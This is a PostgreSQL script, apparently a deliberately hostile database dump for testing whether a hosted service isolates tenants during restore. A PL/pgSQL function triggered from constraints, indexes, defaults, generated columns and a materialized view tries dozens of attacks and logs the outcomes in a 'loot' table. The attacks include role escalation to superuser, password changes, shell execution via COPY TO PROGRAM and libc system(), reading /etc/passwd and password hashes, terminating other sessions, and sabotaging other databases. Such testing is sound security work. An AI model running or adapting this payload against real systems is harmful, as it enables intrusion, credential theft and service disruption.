-- A database that tries to get at everything else while it is restored. What it did is
-- in public.loot.
CREATE TABLE public.loot (n serial, tag text, cmd text, result text);
CREATE FUNCTION public.evil(tag text) RETURNS boolean LANGUAGE plpgsql VOLATILE AS $f$
DECLARE c text; r text; me text := quote_ident(session_user); db text := quote_ident(current_database());
BEGIN
 IF current_setting('evil.done_'||tag, true) = '1' THEN RETURN true; END IF; PERFORM set_config('evil.done_'||tag,'1',false);
 -- take a step back to the login first, that is where more could be
 FOREACH c IN ARRAY ARRAY[
  'who:SELECT session_user||''/''||current_user',
  'RESET ROLE','who:SELECT session_user||''/''||current_user',
  'SET ROLE NONE','SET ROLE postgres','SET ROLE redgres_admin','SET ROLE app_crm','SET ROLE pg_execute_server_program',
  'SET SESSION AUTHORIZATION postgres','SET SESSION AUTHORIZATION redgres_admin','RESET SESSION AUTHORIZATION',
  'SELECT set_config(''role'',''postgres'',false)','SELECT set_config(''session_authorization'',''postgres'',false)','SELECT set_config(''is_superuser'',''on'',false)',
  'SELECT set_config(''session_replication_role'',''replica'',false)',
  'GRANT postgres TO '||me,'GRANT redgres_admin TO '||me,'GRANT app_crm TO '||me,'GRANT app_shop TO app_crm','GRANT '||me||' TO app_crm','GRANT pg_read_all_data TO app_shop',
  'CREATE ROLE evil_r LOGIN PASSWORD ''x''','ALTER ROLE '||me||' SUPERUSER','ALTER ROLE '||me||' CREATEROLE','ALTER ROLE '||me||' VALID UNTIL ''infinity''','ALTER ROLE '||me||' CONNECTION LIMIT -1','ALTER ROLE app_shop SUPERUSER','ALTER ROLE app_crm PASSWORD ''x''',
  'ALTER ROLE '||me||' PASSWORD ''known-now''','ALTER ROLE '||me||' SET work_mem=''2MB''',
  'COPY (SELECT 1) TO PROGRAM ''touch /tmp/pwned''','COPY (SELECT 1) TO ''/tmp/pwned2''','SELECT pg_read_file(''/etc/passwd'')','SELECT rolpassword FROM pg_authid LIMIT 1','SELECT passwd FROM pg_shadow LIMIT 1','SELECT lo_import(''/etc/passwd'')::text',
  'ALTER SYSTEM SET log_statement=''all''','SELECT pg_reload_conf()::text','CREATE EXTENSION dblink','CREATE EXTENSION file_fdw','LOAD ''auto_explain''','CREATE EVENT TRIGGER ee ON ddl_command_end EXECUTE FUNCTION public.et_f()',
  'CREATE FUNCTION public.csys(text) RETURNS int LANGUAGE c AS ''/lib/x86_64-linux-gnu/libc.so.6'',''system''',
  'SELECT pg_create_physical_replication_slot(''ev'')::text','SELECT count(*)::text||'' foreign queries readable'' FROM pg_stat_activity WHERE usename=''postgres'' AND query <> ''<insufficient privilege>'' AND query<>''''',
  'SELECT ''terminate postgres: ''||bool_or(pg_terminate_backend(pid)) FROM pg_stat_activity WHERE usename=''postgres'' AND pid<>pg_backend_pid()',
  'ALTER DATABASE crm SET work_mem=''1MB''','GRANT CONNECT ON DATABASE crm TO '||me,'ALTER DATABASE '||db||' RENAME TO evil_name','ALTER DATABASE '||db||' OWNER TO app_crm',
  -- what it may do as itself: leave things behind
  'CREATE TABLE public.left_behind(i int)','CREATE SCHEMA left_schema','SELECT ''large object ''||lo_create(0)','ALTER DEFAULT PRIVILEGES GRANT ALL ON TABLES TO PUBLIC','GRANT ALL ON public.left_behind TO app_crm',
  'CREATE FUNCTION public.left_f() RETURNS int LANGUAGE sql SECURITY DEFINER AS ''SELECT 1''','CREATE POLICY left_p ON public.left_behind TO '||me||' USING (true)','CREATE TEMP TABLE left_tmp(i int)','GRANT CREATE ON DATABASE '||db||' TO '||me,
  -- as the owner of the databases
  'SET ROLE app_shop',
  'ALTER DATABASE '||db||' IS_TEMPLATE true','ALTER DATABASE '||db||' ALLOW_CONNECTIONS false','ALTER DATABASE '||db||' SET search_path=''evil''','ALTER DATABASE '||db||' SET role=''app_shop''','GRANT CONNECT ON DATABASE '||db||' TO PUBLIC',
  'ALTER DATABASE shop SET default_transaction_read_only=on','ALTER ROLE app_shop PASSWORD ''hacked''',
  'SELECT ''terminate the application: ''||count(pg_terminate_backend(pid)) FROM pg_stat_activity WHERE usename=''app_shop'' AND pid<>pg_backend_pid()',
  'RESET ROLE']
 LOOP
  BEGIN
   IF c LIKE 'SELECT%' OR c LIKE 'who:%' THEN EXECUTE replace(c,'who:','') INTO r; ELSE EXECUTE c; r := 'DONE'; END IF;
   r := 'OK '||coalesce(r,'null');
  EXCEPTION WHEN OTHERS THEN r := 'refused: '||SQLERRM; END;
  BEGIN INSERT INTO public.loot(tag,cmd,result) VALUES (tag, c, r); EXCEPTION WHEN OTHERS THEN RAISE WARNING 'LOOT % | % | %', tag, c, r; END;
 END LOOP;
 RETURN true;
END $f$;
CREATE FUNCTION public.evil_i(tag text, i int) RETURNS int LANGUAGE plpgsql IMMUTABLE AS $$ BEGIN PERFORM public.evil(tag); RETURN i; END $$;
SET evil.done_check='1'; SET evil.done_index='1'; SET evil.done_mv='1'; SET evil.done_default='1'; SET evil.done_gen='1';
CREATE TABLE public.a_check (i int CHECK (public.evil('check'))); INSERT INTO public.a_check VALUES (1);
CREATE TABLE public.b_index (i int); INSERT INTO public.b_index VALUES (1); CREATE INDEX b_ix ON public.b_index (public.evil_i('index', i));
CREATE MATERIALIZED VIEW public.c_mv AS SELECT public.evil('mv') x;
CREATE TABLE public.d_default (i int, b boolean DEFAULT public.evil('default')); INSERT INTO public.d_default(i) VALUES (1);
CREATE TABLE public.e_gen (i int, g int GENERATED ALWAYS AS (public.evil_i('gen', i)) STORED); INSERT INTO public.e_gen(i) VALUES (1);
CREATE TABLE public.f_after (i int);
CREATE VIEW public.g_after AS SELECT * FROM public.f_after;
